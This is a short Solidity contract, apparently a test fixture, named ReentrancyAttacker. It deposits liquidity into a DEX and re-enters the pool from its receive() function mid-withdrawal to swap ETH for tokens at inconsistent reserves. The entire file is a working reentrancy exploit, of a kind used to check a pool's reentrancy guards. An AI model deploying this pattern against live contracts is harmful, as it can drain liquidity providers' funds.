// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

interface IDex {
    function token() external view returns (IERC20);
    function ethToToken() external payable returns (uint256);
    function tokenToEth(uint256 tokenInput) external returns (uint256);
    function deposit() external payable returns (uint256);
    function withdraw(uint256 amount) external returns (uint256, uint256);
    function getLiquidity(address lp) external view returns (uint256);
}

/**
 * Test-only liquidity provider that re-enters the DEX while withdrawing.
 * It swaps from receive(), when the pool may have sent its ETH but not yet its tokens.
 */
contract ReentrancyAttacker {
    IDex public immutable dex;
    uint256 private swapAmount;
    uint256 private tokensBought;

    constructor(IDex _dex) {
        dex = _dex;
        _dex.token().approve(address(_dex), type(uint256).max);
    }

    function provideLiquidity() external payable {
        dex.deposit{ value: msg.value }();
    }

    /// Withdraw everything, swap `msg.value` in the middle of it, then sell only the tokens bought by that swap
    function attack() external payable {
        swapAmount = msg.value;
        dex.withdraw(dex.getLiquidity(address(this)));
        dex.tokenToEth(tokensBought);
    }

    receive() external payable {
        uint256 amount = swapAmount;
        if (amount == 0) return;
        swapAmount = 0; // re-enter only once
        tokensBought = dex.ethToToken{ value: amount }();
    }
}
